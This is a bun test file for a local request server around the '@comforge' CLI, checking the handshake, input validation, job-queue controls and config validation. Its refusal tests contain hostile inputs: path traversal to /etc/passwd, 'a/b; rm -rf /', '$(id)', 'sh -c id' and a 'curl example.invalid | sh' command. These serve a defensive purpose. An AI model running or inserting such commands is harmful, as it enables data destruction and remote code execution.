import { describe, expect, test } from "bun:test";
import { readFileSync, symlinkSync, writeFileSync } from "node:fs";
import path from "node:path";
import { call, revisionOf } from "../host.ts";
import { MAX_REQUEST_BYTES, PROTOCOL } from "../protocol.ts";
import { METHODS, ROUTES } from "../routes.ts";
import { handleLine, hello, linesOf, serve } from "../serve.ts";
import { configOf, DIGEST, fixture, REPO } from "./fixture.ts";

const ok = (r: Awaited<ReturnType<typeof call>>) => {
  if (!r.ok) throw new Error(`${r.error.code}: ${r.error.message}`);
  return r.result as Record<string, unknown>;
};
const PINS = JSON.parse(readFileSync(path.join(import.meta.dir, "../../package.json"), "utf8")).dependencies as {
  "@comforge/cli": string;
  "@comforge/dispatch": string;
};
const refused = (r: Awaited<ReturnType<typeof call>>) => {
  if (r.ok) throw new Error("expected a refusal");
  return r.error;
};

describe("handshake", () => {
  test("names the protocol, the pinned versions and every method", () => {
    const h = hello();
    expect(h.protocol).toBe(PROTOCOL);
    expect(h.versions.cli).toBe(PINS["@comforge/cli"]);
    expect(h.versions.dispatch).toBe(PINS["@comforge/dispatch"]);
    expect(h.methods).toEqual(METHODS);
    expect(h.methods).toContain("status");
  });

  test("the bundled packages are the exact versions the manifest pins", () => {
    const manifest = JSON.parse(readFileSync(path.join(import.meta.dir, "../../package.json"), "utf8"));
    expect(manifest.dependencies["@comforge/cli"]).toBe(hello().versions.cli);
    expect(manifest.dependencies["@comforge/dispatch"]).toBe(hello().versions.dispatch);
  });
});

describe("protocol", () => {
  const f = fixture();
  const options = { env: f.env, configFile: f.configFile };

  test("refuses what is not a request, without running anything", async () => {
    expect(refused(await handleLine("not json", options)).code).toBe("protocol-invalid");
    expect(refused(await handleLine('{"id":"a","method":"status","extra":1}', options)).code).toBe("protocol-invalid");
    expect(refused(await handleLine('{"id":"../a","method":"status"}', options)).code).toBe("protocol-invalid");
    expect(refused(await handleLine("x".repeat(MAX_REQUEST_BYTES + 1), options)).code).toBe("request-too-large");
  });

  test("has no generic route: an unknown method and an unknown parameter are refused", async () => {
    for (const method of ["exec", "shell", "run", "watch", "adapter", "enqueue", "__proto__", "constructor"])
      expect(refused(await call("a", method, {}, options)).code).toBe("method-unknown");
    expect(refused(await call("a", "status", { config: "/etc/passwd" }, options)).code).toBe("params-invalid");
    expect(refused(await call("a", "doctor", { offline: true, "--execute": true }, options)).code).toBe("params-invalid");
  });

  test("an identifier that is not one never reaches the engine", async () => {
    for (const jobId of ["../../etc/passwd", "job-XYZ", "--execute", `job-${"a".repeat(31)}`, `job-${"a".repeat(32)} --execute`])
      expect(refused(await call("a", "inspect", { jobId }, options)).code).toBe("params-invalid");
    expect(refused(await call("a", "doctor", { repository: "a/b; rm -rf /" }, options)).code).toBe("params-invalid");
    expect(refused(await call("a", "events", { since: "$(id)" }, options)).code).toBe("params-invalid");
    expect(refused(await call("a", "events", { limit: 100000 }, options)).code).toBe("params-invalid");
  });

  test("no read route can pass a writing flag", () => {
    const sample: Record<string, Record<string, unknown>> = {
      inspect: { jobId: `job-${"a".repeat(32)}` },
      retryPlan: { jobId: `job-${"a".repeat(32)}` },
      recoverPlan: { jobId: `job-${"a".repeat(32)}` },
      answerPlan: { jobId: `job-${"a".repeat(32)}`, requestId: `req-${"a".repeat(32)}`, text: "--execute" },
      // Issue #206 R2: the reconciliation plan reads the engine's evidence and writes nothing.
      reconcilePlan: { jobId: `job-${"a".repeat(32)}`, pullRequest: 7, expectHead: "b".repeat(40) },
      // Issue #206 R4: discovery reads files; the handshake is a control, never a read.
      mcpServers: { repositoryKey: "widgets" },
      // Issue #216: an estimate, a handoff and the takeover's plans write nothing.
      estimate: { jobId: `job-${"a".repeat(32)}`, model: "sonnet", effort: "low" },
      handoff: { jobId: `job-${"a".repeat(32)}`, client: "codex" },
      takeoverPlan: { jobId: `job-${"a".repeat(32)}` },
      returnPlan: { jobId: `job-${"a".repeat(32)}` },
    };
    const run = `aud-run-${"a".repeat(32)}`;
    const checkout = "/repositories/example";
    for (const [name, route] of Object.entries(ROUTES)) {
      if (route.kind !== "read") continue;
      const base =
        route.scope === "repository"
          ? {
              checkout,
              ...(name === "knowledgeSearch" ? { query: "release" } : {}),
              ...(name === "agentPreview" ? { client: "claude-code" } : {}),
              // Issue #241: a setup plan is a preview; only onboardingApply writes.
              ...(name === "onboardingPlan" ? { profile: "connected", agents: ["codex"] } : {}),
              ...(name === "packagesPreview" ? { packages: ["@comforge/cli@0.26.0"] } : {}),
              ...(name === "knowledgeGet" ? { path: "docs/decisions/0001.md" } : {}),
              ...(name === "specPublishPlan" ? { ticket: "DEMO-1", title: "A title", body: "--execute" } : {}),
              ...(name === "artifactsPlan" ? { issue: 7, files: ["/tmp/a.md"], purpose: "input" } : {}),
              ...(name === "artifactsList" ? { issue: 7 } : {}),
              ...(name === "artifactsListPull" ? { pr: 7 } : {}),
              ...(name === "artifactsFetch" ? { target: "issue", number: 7, id: "art_0123456789abcdef01234567", output: "/private/dir/file" } : {}),
              ...(name === "reviewList" ? { pr: 7 } : {}),
              ...(name === "auditPlan" ? { scopes: ["security"], mode: "deep", model: "sonnet" } : {}),
              ...(["auditStatus", "auditReport", "auditHandoff"].includes(name) ? { runId: run } : {}),
              ...(name === "auditDraft" ? { runId: run, findings: ["b".repeat(64)] } : {}),
              ...(name === "auditCompare" ? { from: run, to: run } : {}),
            }
          : {};
      const { args } = route.argv(route.params.parse(sample[name] ?? base) as never);
      expect(args).not.toContain("--write");
      expect(args).not.toContain("--force");
      expect(args).not.toContain("--rebuild");
      const flags = args.filter((a, i) => a.startsWith("--") && args[i - 1] !== "--text");
      expect(flags).not.toContain("--execute");
      expect(flags).not.toContain("--record");
      expect(["pause", "resume", "cancel", "authorize", "enqueue", "watch", "run", "adapter", "mcp-probe"]).not.toContain(args[0] as string);
    }
  });

  test("serves requests line by line and stops when its input ends", async () => {
    const written: string[] = [];
    async function* input() {
      yield '{"id":"r1","method":"versions"}\n{"id":"r2","meth';
      yield 'od":"nope"}\n\n';
    }
    await serve(options, { lines: linesOf(input()), write: (t) => written.push(t) });
    const lines = written.map((t) => JSON.parse(t));
    expect(lines[0].type).toBe("hello");
    expect(lines.find((l) => l.id === "r1").result.dispatch).toBe(PINS["@comforge/dispatch"]);
    expect(lines.find((l) => l.id === "r2").error.code).toBe("method-unknown");
  });
});

describe("the queue, read and controlled through the pinned CLI", () => {
  test("status, inspect and events project the engine's own records", async () => {
    const f = fixture();
    const options = { env: f.env, configFile: f.configFile };
    await f.seed.scan({ record: true });
    const status = ok(await call("s", "status", {}, options)) as unknown as {
      jobs: { jobId: string; issue: number; state: string; authorized: boolean }[];
      paused: boolean;
      heartbeat: { stale: boolean };
    };
    expect(status.jobs.map((j) => j.issue).sort()).toEqual([18, 42]);
    expect(status.jobs.every((j) => j.state === "awaiting_authorization" && !j.authorized)).toBe(true);
    // No watcher has ever run here: the engine says so itself, and the app must not say otherwise.
    expect(status.heartbeat.stale).toBe(true);
    const job = status.jobs.find((j) => j.issue === 42) as { jobId: string };
    const inspected = ok(await call("i", "inspect", { jobId: job.jobId }, options)) as unknown as {
      job: { candidate: { specDigest: string; repository: string } };
    };
    expect(inspected.job.candidate.specDigest).toBe(DIGEST);
    expect(inspected.job.candidate.repository).toBe(REPO);
    const page = ok(await call("e", "events", { limit: 1 }, options)) as unknown as {
      events: { eventId: string }[];
      nextCursor: string;
      more: boolean;
    };
    expect(page.events).toHaveLength(1);
    expect(page.more).toBe(true);
    const next = ok(await call("e", "events", { since: page.nextCursor }, options)) as unknown as {
      events: { eventId: string }[];
    };
    expect(next.events.map((e) => e.eventId)).not.toContain(page.events[0]?.eventId);
  });

  test("pause and resume are the engine's own flag; a cancel is the engine's own outcome", async () => {
    const f = fixture();
    const options = { env: f.env, configFile: f.configFile };
    await f.seed.scan({ record: true });
    expect(ok(await call("p", "pause", {}, options)).paused).toBe(true);
    expect(ok(await call("s", "status", {}, options)).paused).toBe(true);
    expect(ok(await call("r", "resume", {}, options)).paused).toBe(false);
    const status = ok(await call("s", "status", {}, options)) as unknown as { jobs: { jobId: string }[] };
    const jobId = status.jobs[0]?.jobId as string;
    const cancelled = ok(await call("c", "cancel", { jobId }, options)) as unknown as { outcome: string; state: string };
    expect(cancelled.outcome).toBe("applied");
    expect(cancelled.state).toBe("cancelled");
    // The same request again is the engine's own refusal, never a second effect.
    expect(refused(await call("c", "cancel", { jobId }, options)).code).toBe("conflict");
  });

  test("a stale or forged control is refused by the engine, with its own code", async () => {
    const f = fixture();
    const options = { env: f.env, configFile: f.configFile };
    await f.seed.scan({ record: true });
    const unknown = refused(await call("x", "cancel", { jobId: `job-${"0".repeat(32)}` }, options));
    expect(unknown.code).toBe("not-found");
    const status = ok(await call("s", "status", {}, options)) as unknown as { jobs: { jobId: string }[] };
    const jobId = status.jobs[0]?.jobId as string;
    // A retry of a job that is neither blocked nor failed changes nothing.
    const plan = await call("x", "retryPlan", { jobId }, options);
    const retried = await call("x", "retry", { jobId }, options);
    expect(plan.ok && retried.ok && (retried.result as { state?: string }).state === "ready").toBe(false);
    // A forged envelope: not signed by a pinned key, so the engine refuses it and nothing runs.
    const forged = refused(await call("x", "authorizeSigned", { jobId, envelope: { authorization: { nonce: "n" }, keyId: "k", signature: "AAAA" } }, options));
    expect(forged.exit).toBeGreaterThan(0);
    const after = ok(await call("s", "status", {}, options)) as unknown as { jobs: { jobId: string; authorized: boolean }[] };
    expect(after.jobs.find((j) => j.jobId === jobId)?.authorized).toBe(false);
  });
});

describe("configuration", () => {
  test("reads the file with the revision a save must name", async () => {
    const f = fixture();
    const read = ok(await call("c", "configRead", {}, { env: f.env, configFile: f.configFile })) as unknown as {
      exists: boolean;
      revision: string;
      config: { repositories: Record<string, { repository: string }> };
    };
    expect(read.exists).toBe(true);
    expect(read.revision).toBe(revisionOf(readFileSync(f.configFile)));
    expect(read.config.repositories.widgets?.repository).toBe(REPO);
  });

  test("a missing file is a state, an unsafe file is a named problem", async () => {
    const f = fixture();
    const missing = ok(await call("c", "configRead", {}, { env: f.env, configFile: path.join(f.root, "absent.json") }));
    expect(missing.exists).toBe(false);
    const link = path.join(f.root, "config", "comforge", "link.json");
    symlinkSync(f.configFile, link);
    const unsafe = ok(await call("c", "configRead", {}, { env: f.env, configFile: link })) as unknown as {
      config: null;
      problem: { code: string };
    };
    expect(unsafe.config).toBeNull();
    expect(unsafe.problem.code).toBe("config-unsafe");
    writeFileSync(f.configFile, "{ not json");
    const broken = ok(await call("c", "configRead", {}, { env: f.env, configFile: f.configFile })) as unknown as {
      problem: { code: string };
    };
    expect(broken.problem.code).toBe("config-invalid");
  });

  test("validates a draft with the engine's own schema", async () => {
    const f = fixture();
    const options = { env: f.env, configFile: f.configFile };
    const good = ok(await call("v", "configValidate", { draft: f.config }, options)) as unknown as {
      ok: boolean;
      text: string;
      revision: string;
    };
    expect(good.ok).toBe(true);
    expect(JSON.parse(good.text)).toEqual(f.config);
    expect(good.revision).toBe(revisionOf(good.text));
    const unknownKey = ok(await call("v", "configValidate", { draft: { ...f.config, shell: "sh -c id" } }, options));
    expect(unknownKey.ok).toBe(false);
    const shellCommand = ok(
      await call(
        "v",
        "configValidate",
        {
          draft: configOf(f.root, {
            repositories: {
              widgets: {
                repository: REPO,
                repositoryId: 4242,
                checkout: path.join(f.root, "widgets"),
                agentPolicy: { mode: "enforce", commands: ["bun test; curl example.invalid | sh"] },
              },
            },
          }),
        },
        options,
      ),
    );
    expect(shellCommand.ok).toBe(false);
    const relative = ok(
      await call(
        "v",
        "configValidate",
        { draft: configOf(f.root, { repositories: { widgets: { repository: REPO, repositoryId: 4242, checkout: "../widgets" } } }) },
        options,
      ),
    );
    expect(relative.ok).toBe(false);
  });
});
